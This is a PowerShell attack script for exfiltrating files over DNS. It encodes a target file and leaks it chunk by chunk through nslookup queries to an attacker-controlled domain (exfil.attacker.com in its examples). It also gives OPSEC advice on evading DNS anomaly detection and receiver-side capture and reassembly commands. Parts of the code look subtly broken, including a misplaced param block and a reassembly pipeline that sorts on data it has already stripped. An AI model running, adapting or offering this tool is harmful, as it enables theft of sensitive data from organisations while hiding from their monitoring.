#Requires -Version 5.1
# ATT&CK: T1048.003 - Exfiltration Over Alternative Protocol: Exfiltration Over DNS
# OPSEC: Triggers 4104 (ScriptBlock logging), 4688 (nslookup.exe per chunk). Each query
#        appears in the target's DNS resolver logs. High query volume to a single domain
#        may trigger DNS anomaly detection. Use -DelayMs to throttle. Queries go to the
#        system resolver by default — use -Server to redirect to an attacker-controlled resolver.

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

param(
    [Parameter(Mandatory)][string]$File,
    [Parameter(Mandatory)][string]$Domain,
    [string]$Server    = "",
    [int]$ChunkSize    = 45,
    [int]$DelayMs      = 0,
    [switch]$Help
)

if ($Help) {
    Get-Help $MyInvocation.MyCommand.Path -Detailed
    exit 1
}

<#
.SYNOPSIS
    DNS exfiltration using nslookup LoLBin. No external tools required.

.DESCRIPTION
    Encodes a file as base64url and transmits it in chunks as DNS subdomain queries to an
    attacker-controlled domain. The data travels inside the query label — not in the response —
    so NXDOMAIN replies are expected and harmless. Effective when outbound TCP is blocked but
    DNS is permitted.

    Query format: <chunk>.<seq>-<total>.<domain>
    Sequence numbers allow out-of-order reassembly on the receiver.

.PARAMETER File
    Path to the file to exfiltrate.

.PARAMETER Domain
    Attacker-controlled apex domain (e.g. exfil.attacker.com). You must control the
    authoritative DNS server for this domain to capture the queries.

.PARAMETER Server
    DNS server to query. Default: system resolver. Use an attacker-controlled resolver
    to avoid sending queries through the target's corporate DNS infrastructure.

.PARAMETER ChunkSize
    Characters per DNS label chunk. Max 63 per DNS spec; default 45 leaves room for
    sequence metadata and avoids triggering label-length alerts.

.PARAMETER DelayMs
    Milliseconds between queries. Use to avoid DNS anomaly detection thresholds. Default: 0.

.EXAMPLE
    .\dns_exfil.ps1 -File C:\Windows\Temp\loot.txt -Domain exfil.attacker.com
    .\dns_exfil.ps1 -File C:\sensitive.zip -Domain exfil.attacker.com -Server 10.10.10.10 -DelayMs 500
    .\dns_exfil.ps1 -File C:\data.txt -Domain d.attacker.com -ChunkSize 30

Receiver setup:
    # Capture on attacker's authoritative DNS server
    tcpdump -i eth0 -n udp port 53 | grep exfil.attacker.com

    # Reassemble (bash on receiver)
    grep 'exfil.attacker.com' dns.log | grep -oP '^[^.]+' | sort -t- -k1,1n | tr -d '\n' | tr -- '-_' '+/' | base64 -d > recovered
#>

if (-not (Test-Path $File)) {
    Write-Host "[-] File not found: $File" -ForegroundColor Red
    exit 2
}

# Base64url encode — replace + and / to make DNS label-safe (no = padding needed per chunk)
$bytes   = [System.IO.File]::ReadAllBytes($File)
$b64     = [Convert]::ToBase64String($bytes) -replace '\+', '-' -replace '/', '_' -replace '=', ''
$total   = [math]::Ceiling($b64.Length / $ChunkSize)

Write-Host "[*] Exfiltrating $File via DNS" -ForegroundColor Yellow
Write-Host "    Encoded size : $($b64.Length) chars" -ForegroundColor White
Write-Host "    Chunks       : $total x ~$ChunkSize chars" -ForegroundColor White
Write-Host "    Domain       : *.$Domain" -ForegroundColor White
Write-Host "    Resolver     : $(if ($Server -ne '') { $Server } else { 'system' })" -ForegroundColor White
Write-Host ""

for ($seq = 0; $seq -lt $total; $seq++) {
    $chunk = $b64.Substring($seq * $ChunkSize, [math]::Min($ChunkSize, $b64.Length - $seq * $ChunkSize))
    $label = "$chunk.$seq-$total.$Domain"

    Write-Progress -Activity "DNS exfil — $Domain" `
                   -Status "$($seq+1)/$total" `
                   -PercentComplete ([int](($seq / $total) * 100))

    # nslookup is present on all Windows versions — NXDOMAIN is expected and ignored
    if ($Server -ne "") {
        & nslookup $label $Server 2>$null | Out-Null
    } else {
        & nslookup $label 2>$null | Out-Null
    }

    if ($DelayMs -gt 0) { Start-Sleep -Milliseconds $DelayMs }
}

Write-Progress -Activity "DNS exfil — $Domain" -Completed
Write-Host "[+] Exfiltration complete — $total queries sent." -ForegroundColor Green
Write-Host ""
Write-Host "[*] Reassemble on receiver (bash):" -ForegroundColor Yellow
Write-Host "    grep '$Domain' dns.log | grep -oP '^[^.]+' | sort -t- -k1,1n | tr -d '\n' | tr -- '-_' '+/' | base64 -d > recovered" -ForegroundColor White
